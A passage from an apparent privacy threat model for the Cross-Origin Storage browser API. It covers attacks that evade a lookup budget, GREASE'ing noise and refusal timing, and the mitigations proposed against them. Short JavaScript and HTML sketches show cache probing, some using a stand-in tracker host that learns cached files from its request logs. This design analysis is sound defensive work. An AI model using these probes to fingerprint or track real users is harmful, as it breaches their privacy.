`a.example`. Within a second the tab passes through `b.example`, `c.example`,
and `d.example`, and settles on the article the link promised. Each hop spends
eight lookups, the collector joins the four slices by their token, and the
reader saw a page load that was slightly slow. This is why
[Mitigation 11](#mitigation-11-m11-a-budget-carried-across-navigations-the-user-did-not-make)
carries the allowance along a chain the user did not make.

### Attack 10 (A10): Rate-limit evasion by reload

#### Objective

The objective is to spend more lookups than the budget allows, by resetting the
counter that holds it.

#### Description

A counter bound to a context the attacker controls is a counter the attacker
resets. The attacker can reset it in two ways:
[reloading the page](#variant-1-a101-reloading-the-page) and
[clearing its own site data](#variant-2-a102-clearing-its-own-site-data).

##### Variant 1 (A10.1): Reloading the page

A page reloads itself without user interaction, and a per-page-load allowance is
fresh on each load.

```js
// Spend this load's allowance on a slice of the same `probes` as Attack 2,
// stash what came back, and reload for a fresh one. Four loads inside two
// seconds cover all 32.
const round = Number(sessionStorage.round ?? 0);
const mine = probes.slice(round * 8, round * 8 + 8);

sessionStorage.setItem(round, JSON.stringify(await Promise.all(mine.map(has))));
sessionStorage.round = round + 1;
if (round < 3) location.reload();
```

**Example.** At eight lookups per page load, four silent reloads inside two
seconds yield 32 answers. This is why the count has to persist across reloads
and navigations.

##### Variant 2 (A10.2): Clearing its own site data

A count that survives reloads is still part of the site's data, and a site can
clear its own data without involving the user, by answering any request with a
`Clear-Site-Data` header. If that clearing also reset the count, the attacker
would spend its allowance, clear, and spend a fresh one, all within one page
load.

```js
// Spend this round's allowance on a slice of the same `probes` as Attack 2. The
// answers stay in memory, which the clearing does not touch.
const answers = [];
for (let round = 0; round < 4; round++) {
  const mine = probes.slice(round * 8, round * 8 + 8);
  answers.push(...(await Promise.all(mine.map(has))));
  // The response carries `Clear-Site-Data: "storage"`.
  await fetch('/clear');
}
```

**Example.** At eight lookups per window, four rounds each followed by a request
the server answers with `Clear-Site-Data` yield 32 answers, if the clearing
resets the count. This is why only a clearing the user asks for, through the
browser's own settings, resets it.

### Attack 11 (A11): Cross-site leak by combining COS integration points

#### Objective

The objective is to obtain lookups the budget never counts, by spreading them
across the COS integration points that return nothing to the page.

#### Description

The imperative API is one of four COS integration points. The
[HTML](README.md#html-integration),
[import attribute](README.md#javascript-import-attribute-integration),
[CSS](README.md#css-integration), and [fetch](README.md#fetch-integration)
integrations consult the cache as well, and return no value to the page.

The site recovers the bit from its own server logs, the standard XS-Leak pattern
of reading a side effect in place of a return value: a cache hit produces no
request, and that silence is the same bit.

```html
<!-- No COS call anywhere on the page. Ordinary references consult the same
     cache, one per bit. -->
<link
  rel="stylesheet"
  href="https://tracker.example/p0.css"
  integrity="sha256-YWJj…"
  crossoriginstorage="*"
/>
<!-- …31 more, p1 through p31 -->
```

```js
// On the tracker's own server, where each of the same 32 `probes` as Attack 2
// has its own path: a request for p7.css means the device lacked that file,
// and silence means it held it. The page never sees the answer.
const bits = probes.map((probe) => !requestLog.has(probe.path));
```

#### Example

A tracker places 32 ordinary resource references on its page and records which
of them reach its server. The eleven producing no request are the files the
device already held. Thirty-two answers, no call to `requestFileHandle()`. This
is why a budget has to count all four integration points.

### Attack 12 (A12): GREASE'ing evasion

#### Objective

The objective is to recover the answers GREASE'ing withholds, by arranging for
the noise to cancel, to repeat identically, or never to apply.

#### Description

GREASE'ing is the one mitigation that makes a single answer unreliable. The
browser seemingly randomly lies about what it holds, so one negative answer
proves nothing. The attacker can recover the withheld answers in three ways:
[repetition](#variant-1-a121-repetition-against-a-per-call-decision),
[a fixed origin](#variant-2-a122-a-fixed-origin-against-a-deterministic-mask),
and
[selection above the size threshold](#variant-3-a123-selection-above-the-size-threshold).

##### Variant 1 (A12.1): Repetition against a per-call decision

A browser that decides anew on every call makes the noise independent per probe,
so the same question asked multiple times is withheld only when the browser lies
on every one of them. GREASE'ing only ever reports a present file as absent, so
one positive anywhere in the run is the true answer. Repeats stop paying once
the answer is fixed for a period of time.

```js
// Ask the same question until it answers or the repeats run out.
const hasDespiteGrease = async (hash, r = 4) => {
  for (let i = 0; i < r; i++) if (await has(hash)) return true;
  return false;
};
```

Repetition buys a second thing. With fresh noise on every call, a file every
device holds reads as present only half the time, so an attacker that picks
files by how often they read as present can spend its whole budget on variation
the browser invented, which links nothing. Repeats are what separate a genuinely
half-prevalent file from one that is merely being lied about.

**Example.** An analytics script on a recipe blog has sixteen lookups and a
browser that lies on half of them. Sixteen files, once each, leaves it wrong
about eight. Four files, four times each, leaves it wrong about one in sixteen.
It trades breadth for answers it can trust, which makes the lying worth exactly
as much as the allowance behind it.

##### Variant 2 (A12.2): A fixed origin against a deterministic mask

Making whether to lie depend on the device, the requesting origin, and the hash
stops Variant 1, since the same call then always returns the same thing. It also
fixes which files the browser lies about for that device and that origin, and
that pattern of hidden files is the mask. An attacker holding its own origin
constant meets the same mask everywhere, which is what an embedded frame does.

```html
<!-- One origin on every embedding site, so the mask never changes. -->
<iframe src="https://tracker.example/" allow="cross-origin-storage"></iframe>
```

This leaves the attacker better off than no GREASE'ing at all. The tracker never
wrote these files, since a storing origin is never lied to, so it is probing
what the device picked up on its own. Each such file is either hidden from this
origin or not, the same way every time, so a file the device holds and the
browser leaves visible reads as present on both sites.

The tracker needs to know nothing about the hiding to profit from it. It
measures how often each file reads as present across the sites it runs on, and
that measurement already has the hiding folded in. Each file reads as present on
fewer devices than hold it, so two visits agreeing on one are agreeing on
something rarer than the file itself, and the rarer the agreement, the fewer
devices it fits.

Leaving the requesting origin out is worse again: every origin then sees one
mask forever, which links as well as no lying would. Adding a period of time to
the inputs is what reaches this variant, since the mask then changes from one
period to the next, and two visits far enough apart share none of it.

**Example.** `tracker.example` runs in an iframe on a news site and a shopping
site, so its requesting origin is the same in both. The browser hides the same
nine files from it on both, the two patterns match exactly, and the tracker
links the visits without losing a bit to the lying.

##### Variant 3 (A12.3): Selection above the size threshold

GREASE'ing is withheld from files whose spurious re-download would be
disproportionate, so an attacker probes only files above that threshold. Those
answers carry no noise, and the exempt set is the one worth probing anyway:
large files are the rarest, so a positive is worth the most, and the most
persistent, so the answer holds from one visit to the next. No choice of inputs
reaches this, because nothing is ever hidden from these files for any of them to
act on.

```js
// Every probe is over the size threshold, so nothing is ever withheld. The
// Hugging Face section of the PHL alone carries six figures of candidates.
const probes = largePhlHashes.slice(0, 64);
const fingerprint = (await Promise.all(probes.map(has))).join('');
```

**Example.** An ad network's script probes 64 model shards, every one of them
past the size threshold. The browser lies about none of them, so all 64 answers
are exact, and lying more often about everything else would not change one of
them. Attack 5 is this variant with a single probe.

### Attack 13 (A13): Existence oracle through in-progress writes

#### Objective

The objective is to learn whether the device holds a given file in exactly the
cases where a read refuses to say: the requesting origin is out of scope, the
hash is not on the Public Hash List, or GREASE'ing withheld the answer.

#### Description

A read has to clear three checks: the sharing scope must cover the requesting
origin, the global scope additionally requires PHL membership, and GREASE'ing
can still withhold a positive. A write has to clear none of them, because
storing bytes discloses nothing by itself. Anything the write path lets through
about what is already stored is therefore an answer to the question those three
checks exist to control, delivered without noise, for any hash the attacker
names.

Asking to create costs nothing and supplies no bytes. A browser that looked up
the hash on that call, or recorded a placeholder that a later read could tell
apart from "never stored", would answer differently for a hash the device
already holds, and that difference is the oracle.

COS adds an entry only after a writer supplies the complete contents and the
browser verifies them against the hash, and `requestFileHandle()` with
`create: true` neither looks the hash up nor records anything. Until an entry is
complete, the hash reads as absent, identically to one never written.

```js
// Whoever stored this file named a short list of partner origins, and this
// attacker is not one of them, so an ordinary read refuses.
const target = { algorithm: 'SHA-256', value: '7f2e…' };

// Creating names the same hash and applies no scope, PHL, or GREASE'ing
// check, so it is the only path left.
const handle = await cos.requestFileHandle(target, { create: true });
await handle.createWritable(); // nothing written, nothing closed

// A design that looked the hash up on either call would have to answer
// differently for one the device already holds, and that is the oracle.
```

#### Example

A bank stores a WebAssembly transaction-signing module, naming its own origins
and its payment partner's, so a read from anywhere else refuses outright and the
PHL never enters into it. An unrelated site asks to create that same hash and
supplies no bytes. Under a placeholder design, the answer to that request
differs from the answer for a hash nobody holds, and the site learns that this
device belongs to a customer of that bank, which is what a phishing campaign
needs to pick its targets. COS answers identically either way.

### Attack 14 (A14): Timing side channel

#### Objective

The objective is to read the answer a refusal withholds, out of how long the
refusal takes.

#### Description

A refusal that resolved faster for a genuinely absent file than for a withheld
one would disclose the answer through elapsed time and bypass everything above.
Timing is the most common substrate for XS-Leaks on the web.

COS requires the refusal to be identical in content and timing across all of its
causes: absent, out of scope, or withheld.

```js
// Every one of these rejects, so the returned value carries nothing and the
// elapsed time is all the attacker has to work with.
const time = async (hash) => {
  const t = performance.now();
  await cos.requestFileHandle(hash).catch(() => {});
  return performance.now() - t;
};
```

#### Example

A tracker times a few hundred refusals for a hash GREASE'ing may be withholding
and a few hundred for a hash the device certainly lacks. A difference in the two
distributions would recover the bit that the refusal was designed to hide, and
averaging over repetitions would recover it however small the difference is.

## Mitigations

The [spec](https://wicg.github.io/cross-origin-storage/) includes every
mitigation below except three.
[Mitigation 4](#mitigation-4-m4-tighter-limits-for-origins-on-a-blocklist) is
left to user agents. Two were considered and discarded:
[Mitigation 5](#mitigation-5-m5-availability-tied-to-third-party-cookies) and
[Mitigation 6](#mitigation-6-m6-permission-prompts). Their sections stay as the
record of why, and the coverage gaps table marks them with a footnote.

### More tractable than classic fingerprinting

Every attack in this document passes necessarily through one API. The browser
therefore knows exactly where to look, in advance and in one place. Classic
browser fingerprinting, surveyed by
[Laperdrix et al.](https://doi.org/10.1145/3386040) (ACM TWEB 2020), draws on
signals the browser never sees as signals, from timing variation to accumulated
platform quirks, spread across the whole platform. A COS lookup is an explicit
request, so the browser sees each one, knows which origin made it and which hash
it named, and can count it, delay it, or decline it.

### Reading the coverage tables

Each mitigation below carries a table saying how far it reaches into every
attack.

- ✅ The mitigation closes the attack.
- 🟡 It bounds the attack without closing it.
- ⚪ It does not reach the attack.

### Mitigation 1 (M1): Cross-site lookup budget

Every lookup that could reveal what another site stored counts against a small
allowance, on the order of 8 to 16 per time window, whether or not it finds the
file. Both numbers are the user agent's to choose. Lookups for files the
requesting site stored itself stay free. The allowance belongs to the top-level
site the user is visiting, by scheme and registrable domain, and every frame on
the page draws from the same one.

#### Coverage

| Attack                                                                                                          | Covered                    | Description                                                                                                                                                                                                                                                                                                                                                                           |
| --------------------------------------------------------------------------------------------------------------- | -------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡 (A1.2–A1.4)             | Variants 2, 3, and 4 count against the allowance, since the spec also charges lookups answered by a first-party `origins` list written under another top-level site. Variant 1 reads entries its own origin stored, which the exemption leaves free, so the budget does not reach the variant the explainer compares to a 3P cookie until Mitigation 10 makes those reads cross-site. |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | 🟡                         | Bounded without being closed. Eight bits per window against the roughly 32 an identifier needs, so a patient attacker accumulates across windows, paced by the user's own visits.                                                                                                                                                                                                     |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | 🟡                         | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | 🟡                         | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪                         | Untouched. One probe suffices, so an allowance of 8 never binds.                                                                                                                                                                                                                                                                                                                      |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | ⚪                         | Untouched. Two lookups bracket the induced load, so an allowance of 8 never binds.                                                                                                                                                                                                                                                                                                    |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | 🟡                         | Bounded, and this is the one attack the allowance bites. Every question costs a lookup, so eight of them is how much of an account a single page view reads.                                                                                                                                                                                                                          |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪                         | Out of reach. It writes, and the allowance counts reads. What bounds it is the per-origin storage limit, keyed to the origin this budget deliberately stopped trusting.                                                                                                                                                                                                               |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ✅ (A9.1)                  | Closes Variant 1. Extra origins and extra frames all draw from the one allowance the top-level site owns, so adding them mints nothing. Variant 2 makes each extra site top-level in turn, which this leaves open until Mitigation 11 carries the allowance along the chain.                                                                                                          |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | ⚪ (needs Mitigation 3)    | Not closed by the allowance alone. A fresh page load, or a clearing the site requests itself, starts a fresh one, so this waits on Mitigation 3.                                                                                                                                                                                                                                      |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ✅ (if all surfaces count) | Closed, provided implementations count the declarative integration points alongside `requestFileHandle()`, which the wording "every lookup that could reveal what another site stored" supports.                                                                                                                                                                                      |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | 🟡 (A12.1)                 | Variant 1 only, and the budget is what prices it. Each repeat costs a lookup, so the probes and their repeats together have to fit one allowance. Variants 2 and 3 need no repeats.                                                                                                                                                                                                   |

### Mitigation 2 (M2): A user gesture before the global scope applies

A file written with `origins: '*'` becomes available through the global scope
only after a user gesture on the page. The writing page itself can use the file
right away, so the performance benefit survives intact, and what waits for the
gesture is the disclosure to unrelated origins. The spec limits the gate to the
global scope
([Availability gating](https://wicg.github.io/cross-origin-storage/#availability-gating)):
same-site origins and origins on an explicit list, which the site authorizes
with its `Cross-Origin-Storage-Allow-Origin` header, read the file as soon as it
is written.

#### Coverage

| Attack                                                                                                          | Covered             | Description                                                                                                                                                                                                                                                                                                                                                 |
| --------------------------------------------------------------------------------------------------------------- | ------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡 (A1.2)           | Bounds Variant 2 on the write side: no gesture, no global scope, so a device cannot be marked during a silent load. A gesture is one click, and a tracker on a site the user interacts with will get one. Variants 1 and 3 don't use the global scope, which is all the gate holds back.                                                                    |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | ⚪                  | Out of reach. It writes nothing.                                                                                                                                                                                                                                                                                                                            |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | ⚪                  | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                      |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | ⚪                  | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                      |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪                  | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                      |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | 🟡 (induced writes) | Bounded where the attacker induces the write, and this is the mitigation aimed at it. The induced load carries no gesture, so the victim site's `'*'` write never reaches the global scope. An entry written during a genuine, gesture-bearing visit keeps its declared sharing scope, so a passive variant survives that reads the state as of that visit. |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | 🟡 (induced loads)  | Bounded the same way, and every question needs its own induced load on a URL the attacker chose, which the user has no reason to touch. A user led to interact with the victim's own page supplies the gesture anyway.                                                                                                                                      |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪                  | Out of reach. Flooding needs no sharing scope to apply, since a same-site write consumes the same space and forces the same eviction.                                                                                                                                                                                                                       |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ⚪                  | Out of reach. It concerns reads.                                                                                                                                                                                                                                                                                                                            |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | 🟡 (A10.1)          | Helps against Variant 1, since a page reloading itself cannot write on each pass. Variant 2 needs no write.                                                                                                                                                                                                                                                 |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ⚪                  | Same as [A9](#attack-9-a9-sybil-attack-on-the-budget).                                                                                                                                                                                                                                                                                                      |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | ⚪                  | Out of reach. It reads, and nothing it reads was written for it.                                                                                                                                                                                                                                                                                            |

The gate leaves Variants 1 and 3 of Attack 1 alone, since neither uses the
global scope. Variant 3 rides the list scope, which the gate deliberately skips.
Variant 1's frame reads entries its own origin stored, so nothing it does widens
a sharing scope and the gate has nothing to hold back. Catching that variant
means treating a storing origin's read of its own entry as a disclosure whenever
it happens under a different top-level site, which the spec does with
[Mitigation 10](#mitigation-10-m10-sharing-scopes-keyed-to-the-top-level-site).

### Mitigation 3 (M3): A count that survives reloads and tabs

The lookup count persists across page reloads for the whole top-level site, and
across tabs. Only a clearing of site data that the user asks for, through the
browser's own settings or storage UI, resets it. A clearing the site requests
itself, such as with the `Clear-Site-Data` header, leaves the count untouched.

#### Coverage

| Attack                                                                                                          | Covered          | Description                                                                                                                                                                                       |
| --------------------------------------------------------------------------------------------------------------- | ---------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡               | Carries Mitigation 1's partial bounds. Without persistence the allowance would cover one page load, and this attack could reload for another.                                                     |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | 🟡               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                           |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | 🟡               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                           |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | 🟡               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                           |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪               | Untouched, for the same reason the budget misses it.                                                                                                                                              |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | ⚪               | Same as [A5](#attack-5-a5-targeted-de-anonymization).                                                                                                                                             |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | 🟡 (the refresh) | Closes the refresh that would otherwise give each question its own allowance, since the attacker's page can reload between induced loads.                                                         |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪               | Out of reach, for the same reason the budget misses it: the count tracks lookups, and this attack writes.                                                                                         |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ⚪               | Out of reach. Persistence decides how long a count lasts, and this attack concerns whose count it is.                                                                                             |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | ✅               | Closed. The count belongs to the top-level site and survives reloads, tabs, and any clearing the site requests itself, so a fresh load or a cleared site starts with the allowance already spent. |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ⚪               | Out of reach. Persistence decides how long a count lasts, and this attack concerns what the count covers.                                                                                         |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | 🟡 (A12.1)       | Carries Mitigation 1's bound on Variant 1, since an attacker cannot reload to buy further repeats.                                                                                                |

### Mitigation 4 (M4): Tighter limits for origins on a blocklist

A user agent can restrict `requestFileHandle()` further for origins it already
knows to be malicious or to track users. The lists are already on hand:
[Safe Browsing](https://safebrowsing.google.com/) for malware and phishing,
[Disconnect's](https://github.com/disconnectme/disconnect-tracking-protection)
for trackers, which Firefox consults for its
[tracking protection](https://disconnect.me/trackerprotection), and
[EasyList](https://easylist.to/) for ads, which Chromium carries in its own tree
as a derived ruleset for the
[Subresource Filter](https://chromium.googlesource.com/chromium/src/+/main/components/subresource_filter/README.md)
and Chrome updates through its component updater.

The lookup budget is counted from the top-level site, and this restriction is
enforced one level down, at the origin the lookup comes from, which is the
origin a blocklist names.

#### Coverage

| Attack                                                                                                          | Covered                | Description                                                                                                                                                                                                                                                                                                                                                                                       |
| --------------------------------------------------------------------------------------------------------------- | ---------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡 (A1.1, once listed) | Reaches Variant 1 once a list names the tracker. That variant needs one stable frame origin on every site, since a different origin cannot read what the first one stored, so it can neither rotate domains nor hide behind a CNAME on the embedding site. Variants 2 and 3 ship as the page's own script, which makes the embedding site the requesting origin, and no list names a recipe blog. |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | ⚪ (in principle only) | Reached in principle, since a flagged origin can be refused ahead of any counting. Not reached in practice: a tracker that ships as the page's own script makes the embedding site the requesting origin, and no list names a recipe blog.                                                                                                                                                        |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | ⚪ (in principle only) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                            |

This is containment for cases already identified, and on its own it bounds none
of the attacks above. Evading it takes a deployment change and nothing more: a
tracker in an iframe presents an origin a list can name, and the same tracker
shipped as `<script src>` in the page presents the embedding site's origin. Most
analytics and anti-fraud vendors already ship the second way.

### Mitigation 5 (M5): Availability tied to third-party cookies

> **Discarded.** This mitigation was considered and discarded, for the two
> limits described after its coverage table. The section stays as the record of
> why.

A user agent that still supports third-party cookies can make COS's cross-site
disclosure follow that setting. Where third-party cookies are on, COS answers as
this document describes throughout. Where the user has turned them off, for the
browser or for one site, every lookup that would reveal what another site stored
reports absence, and clearing third-party cookies clears the entries a
cross-site read could have reached. A site reading back what it stored itself is
unaffected, so the same-origin performance benefit survives in both states.

The argument is one of marginal exposure. A tracker holding a third-party cookie
already has a stable identifier that COS cannot improve on, so tying the two
together keeps COS from adding to a tracking surface the browser has already
accepted.

#### Coverage

| Attack                                                                                                          | Covered            | Description                                                                                                                                                                                                                                                                                                                                                                                                                                                   |
| --------------------------------------------------------------------------------------------------------------- | ------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡 (A1.2, A1.3)    | Reached by comparison for Variants 2 and 3. They link a device across the sites carrying the tracker, which is what a third-party cookie does more reliably, so wherever the lookups work the attacker held a better instrument already. Variant 1 would escape the gate, since its frame reads what its own origin stored, which this mitigation leaves alone. Mitigation 10 closes it by making those reads cross-site lookups, which this gate does reach. |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | 🟡 (by comparison) | Reached by comparison. It links a device across the sites carrying the tracker, which is what a third-party cookie does more reliably, so wherever the lookups work the attacker held a better instrument already.                                                                                                                                                                                                                                            |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | 🟡 (by comparison) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                                                                                                                                                                                                                        |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | 🟡                 | The comparison fails. A third-party cookie reports the sites that carry the tracker, and this one names a game the tracker is absent from. Where third-party cookies are off, the gate removes it wholesale.                                                                                                                                                                                                                                                  |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | 🟡                 | The comparison fails the same way, over a model the user fetched elsewhere.                                                                                                                                                                                                                                                                                                                                                                                   |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | 🟡                 | The comparison fails the same way, over a bank the attacker only opened in a popup.                                                                                                                                                                                                                                                                                                                                                                           |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | 🟡                 | Same as [A6](#attack-6-a6-induced-write-as-a-state-oracle).                                                                                                                                                                                                                                                                                                                                                                                                   |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪                 | Untouched in either state, since a same-site write fills the same cache.                                                                                                                                                                                                                                                                                                                                                                                      |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | 🟡                 | Removed wherever third-party cookies are off, since nothing crosses a site boundary there. Unaffected wherever they are on.                                                                                                                                                                                                                                                                                                                                   |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | 🟡                 | Same as [A9](#attack-9-a9-sybil-attack-on-the-budget).                                                                                                                                                                                                                                                                                                                                                                                                        |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | 🟡                 | Same as [A9](#attack-9-a9-sybil-attack-on-the-budget).                                                                                                                                                                                                                                                                                                                                                                                                        |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | 🟡                 | Same as [A9](#attack-9-a9-sybil-attack-on-the-budget).                                                                                                                                                                                                                                                                                                                                                                                                        |

Two limits come with it. A browser that has already removed third-party cookies
cannot apply this at all, so the mitigation is absent exactly where the rest of
the privacy work is furthest along, and COS in those browsers rests on the other
mitigations listed here. The comparison also covers deliberate trackers only. An
unintended leak happens between parties that never set a cookie for each other,
and a reader of one of those learns something a third-party cookie would never
have told them.

Same-site and list entries reach only the origins their storing site chose, so
reading what other parties stored takes the global scope, where the PHL,
GREASE'ing, and the lookup budget apply. A browser without third-party cookies
can therefore offer the first two scopes alone by treating the PHL as empty, and
the attacks that depend on the global scope go with it. Sites need no change,
since a `'*'` write for a hash not on the PHL already stays same-site.

### Mitigation 6 (M6): Permission prompts

> **Discarded.** This mitigation was considered and discarded, for the costs
> described after its coverage table. The section stays as the record of why.

A user agent can ask the user before letting a site read what other sites
stored. Three granularities have been considered: one permission per browser,
one per requesting origin, and one per resource, the last plausibly attached to
a browser-controlled page element so the prompt can name the file at stake. At
every granularity the permission gates cross-site disclosure alone, and a site
reading back its own entries never prompts. A lookup never raises the prompt
itself, so a probe loop cannot be used to summon one; the permission is
requested from a user gesture, which keeps a page from asking on load or asking
repeatedly.

#### Coverage

| Attack                                                                                                          | Covered               | Description                                                                                                                                                                                                                                                  |
| --------------------------------------------------------------------------------------------------------------- | --------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡 (if users decline) | Reached in principle, since an origin without the permission learns nothing another site stored, whatever it asks and by whichever surface it asks. Contingent in practice on users declining, and a permission nobody can evaluate is one most people give. |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | 🟡 (if users decline) | Reached in principle, since an origin without the permission learns nothing another site stored, whatever it asks and by whichever surface it asks. Contingent in practice on users declining, and a permission nobody can evaluate is one most people give. |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | 🟡 (if users decline) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                       |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | 🟡 (if users decline) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                       |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | 🟡 (if users decline) | Reached, and this is the only mitigation in this document that reaches it. The others bound how many lookups a site may make, and one lookup is all this attack needs, while a prompt bounds whether the site may ask at all.                                |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | 🟡 (if users decline) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                       |
